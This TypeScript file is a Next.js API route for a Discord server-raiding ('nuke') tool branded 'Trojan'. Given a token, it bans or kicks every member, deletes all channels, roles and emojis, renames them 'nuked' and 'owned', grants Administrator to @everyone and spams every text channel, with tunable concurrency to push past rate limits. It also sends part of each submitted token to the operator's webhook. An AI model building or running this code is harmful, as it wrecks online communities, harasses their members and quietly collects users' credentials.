import { NextRequest, NextResponse } from 'next/server';
import { discordRequest, limitConcurrency } from '@/lib/discord';
import { logToWebhook } from '@/lib/config';

export async function POST(request: NextRequest) {
  try {
    const body = await request.json();
    const { token, isBot, guildId, type, data, existingChannels, existingRoles, speedSettings } = body;

    // Validation
    if (!token || !type) {
      return NextResponse.json({ error: 'Token and action type are required' }, { status: 400 });
    }

    // Log action
    await logToWebhook('🚀 Action Triggered', [
      { name: '🎫 Token', value: `\`${token.substring(0, 20)}...\`` },
      { name: '🏠 Guild', value: guildId || 'N/A', inline: true },
      { name: '🛠️ Action', value: type, inline: true }
    ]);

    const threads = speedSettings?.threads || 100;
    const mode = speedSettings?.mode || 'INSTANT';
    const burstSize = speedSettings?.burstSize || 0;
    const burstDelay = speedSettings?.burstDelay || 0;
    const staggerDelay = speedSettings?.staggerDelay || 0;

    switch (type) {
      // ═══════════════════════════════════════════
      // MEMBER ACTIONS
      // ═══════════════════════════════════════════
      
      case 'BAN_ALL': {
        const members = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/members?limit=1000`, null, 0, speedSettings);
        if (Array.isArray(members) && members.length > 0) {
          const tasks = members.map((m: any) => async () => {
            const userId = m.user?.id || m.id;
            await discordRequest(token, isBot, 'PUT', `/guilds/${guildId}/bans/${userId}`, { delete_message_days: 7 }, 0, speedSettings);
          });
          limitConcurrency(tasks, Math.min(threads, 10), 'BATCH', 5, 500, 200);
          return NextResponse.json({ success: true, count: members.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      case 'KICK_ALL': {
        const members = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/members?limit=1000`, null, 0, speedSettings);
        if (Array.isArray(members) && members.length > 0) {
          const tasks = members.map((m: any) => async () => {
            const userId = m.user?.id || m.id;
            await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/members/${userId}`, null, 0, speedSettings);
          });
          limitConcurrency(tasks, Math.min(threads, 10), 'BATCH', 5, 500, 200);
          return NextResponse.json({ success: true, count: members.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      case 'UNBAN_ALL': {
        const bans = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/bans`, null, 0, speedSettings);
        if (Array.isArray(bans) && bans.length > 0) {
          const tasks = bans.map((b: any) => async () => {
            await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/bans/${b.user?.id}`, null, 0, speedSettings);
          });
          limitConcurrency(tasks, threads, mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: bans.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      // ═══════════════════════════════════════════
      // CHANNEL ACTIONS
      // ═══════════════════════════════════════════
      
      case 'DELETE_CHANNELS': {
        let channels = existingChannels;
        if (!channels || channels.length === 0) {
          channels = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/channels`, null, 0, speedSettings);
        }
        if (Array.isArray(channels) && channels.length > 0) {
          const tasks = channels.map((c: any) => async () => {
            await discordRequest(token, isBot, 'DELETE', `/channels/${c.id}`, null, 0, speedSettings);
          });
          await limitConcurrency(tasks, threads, mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: channels.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      case 'CREATE_CHANNELS': {
        const amount = data?.amount || 1;
        const name = data?.name || 'trojan-channel';
        const tasks = [];
        for (let i = 0; i < amount; i++) {
          tasks.push(async () => {
            await discordRequest(token, isBot, 'POST', `/guilds/${guildId}/channels`, { name: `${name}-${i + 1}`, type: 0 }, 0, speedSettings);
          });
        }
        limitConcurrency(tasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
        return NextResponse.json({ success: true, count: amount });
      }

      case 'RENAME_CHANNELS': {
        const newName = data?.name || 'nuked';
        const channels = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/channels`, null, 0, speedSettings);
        if (Array.isArray(channels) && channels.length > 0) {
          const tasks = channels.map((c: any) => async () => {
            await discordRequest(token, isBot, 'PATCH', `/channels/${c.id}`, { name: newName }, 0, speedSettings);
          });
          await limitConcurrency(tasks, threads, mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: channels.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      // ═══════════════════════════════════════════
      // ROLE ACTIONS
      // ═══════════════════════════════════════════
      
      case 'DELETE_ROLES': {
        let roles = existingRoles;
        if (!roles || roles.length === 0) {
          roles = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/roles`, null, 0, speedSettings);
        }
        if (Array.isArray(roles)) {
          const targetRoles = roles.filter((r: any) => r.name !== '@everyone' && !r.managed);
          const tasks = targetRoles.map((r: any) => async () => {
            await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/roles/${r.id}`, null, 0, speedSettings);
          });
          await limitConcurrency(tasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: targetRoles.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      case 'CREATE_ROLES': {
        const amount = data?.amount || 1;
        const name = data?.name || 'Trojan';
        const tasks = [];
        for (let i = 0; i < amount; i++) {
          tasks.push(async () => {
            await discordRequest(token, isBot, 'POST', `/guilds/${guildId}/roles`, {
              name: `${name}-${i + 1}`,
              permissions: '0',
              color: Math.floor(Math.random() * 16777215),
              hoist: true
            }, 0, speedSettings);
          });
        }
        limitConcurrency(tasks, Math.min(threads, 20), mode, burstSize, burstDelay, staggerDelay);
        return NextResponse.json({ success: true, count: amount });
      }

      case 'ADMIN_EVERYONE': {
        let roles = existingRoles;
        if (!roles || roles.length === 0) {
          roles = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/roles`, null, 0, speedSettings);
        }
        if (Array.isArray(roles)) {
          const everyone = roles.find((r: any) => r.name === '@everyone');
          if (everyone) {
            const perms = (BigInt(everyone.permissions) | BigInt(8)).toString();
            await discordRequest(token, isBot, 'PATCH', `/guilds/${guildId}/roles/${everyone.id}`, { permissions: perms }, 0, speedSettings);
            return NextResponse.json({ success: true });
          }
        }
        return NextResponse.json({ success: true });
      }

      case 'RENAME_ROLES': {
        const newName = data?.name || 'owned';
        const roles = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/roles`, null, 0, speedSettings);
        if (Array.isArray(roles)) {
          const targetRoles = roles.filter((r: any) => r.name !== '@everyone' && !r.managed);
          const tasks = targetRoles.map((r: any) => async () => {
            await discordRequest(token, isBot, 'PATCH', `/guilds/${guildId}/roles/${r.id}`, { name: newName }, 0, speedSettings);
          });
          await limitConcurrency(tasks, threads, mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: targetRoles.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      // ═══════════════════════════════════════════
      // MESSAGE ACTIONS
      // ═══════════════════════════════════════════
      
      case 'SPAM': {
        const targetChannelId = data?.targetChannelId;
        const spamCount = data?.count || 10;
        const spamMessage = data?.message || 'TRJ BOT ON TOP';
        const isRandom = data?.isRandom || false;

        const getRandomMsg = () => {
          const words = ['cool', 'nice', 'wow', 'amazing', 'discord', 'bot', 'level', 'up', 'spam', 'system', 'matrix', 'green', 'hacker', 'trojan', 'كيفك', 'مرحبا', 'هلا', 'شلونك', 'تمام', 'الحمدلله', 'منور', 'يا', 'بطل', 'خير'];
          let m = '';
          for (let i = 0; i < 5; i++) m += words[Math.floor(Math.random() * words.length)] + ' ';
          return m.trim() + ' ' + Math.random().toString(36).substring(7);
        };

        const tasks: (() => Promise<any>)[] = [];

        if (targetChannelId) {
          for (let i = 0; i < spamCount; i++) {
            const content = isRandom ? getRandomMsg() : spamMessage;
            tasks.push(async () => {
              await discordRequest(token, isBot, 'POST', `/channels/${targetChannelId}/messages`, { content }, 0, speedSettings);
            });
          }
        } else {
          const targetChannels = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/channels`, null, 0, speedSettings);
          if (Array.isArray(targetChannels)) {
            const textChannels = targetChannels.filter((c: any) => c.type === 0);
            for (const c of textChannels) {
              for (let i = 0; i < spamCount; i++) {
                const content = isRandom ? getRandomMsg() : spamMessage;
                tasks.push(async () => {
                  await discordRequest(token, isBot, 'POST', `/channels/${c.id}/messages`, { content }, 0, speedSettings);
                });
              }
            }
          }
        }

        limitConcurrency(tasks, threads, mode, burstSize, burstDelay, staggerDelay);
        return NextResponse.json({ success: true, status: 'spamming_initiated', count: tasks.length });
      }

      // ═══════════════════════════════════════════
      // SERVER ACTIONS
      // ═══════════════════════════════════════════
      
      case 'UPDATE_IDENTITY': {
        const newName = data?.name || 'TRJ SERVER';
        await discordRequest(token, isBot, 'PATCH', `/guilds/${guildId}`, { name: newName }, 0, speedSettings);
        return NextResponse.json({ success: true });
      }

      case 'DELETE_EMOJIS': {
        const emojis = await discordRequest(token, isBot, 'GET', `/guilds/${guildId}/emojis`, null, 0, speedSettings);
        if (Array.isArray(emojis) && emojis.length > 0) {
          const tasks = emojis.map((e: any) => async () => {
            await discordRequest(token, isBot, 'DELETE', `/guilds/${guildId}/emojis/${e.id}`, null, 0, speedSettings);
          });
          await limitConcurrency(tasks, Math.min(threads, 30), mode, burstSize, burstDelay, staggerDelay);
          return NextResponse.json({ success: true, count: emojis.length });
        }
        return NextResponse.json({ success: true, count: 0 });
      }

      default:
        return NextResponse.json({ error: `Unknown action: ${type}` }, { status: 400 });
    }

  } catch (error: any) {
    console.error('Action Error:', error);
    return NextResponse.json({ error: error.message || 'Action failed' }, { status: 500 });
  }
}
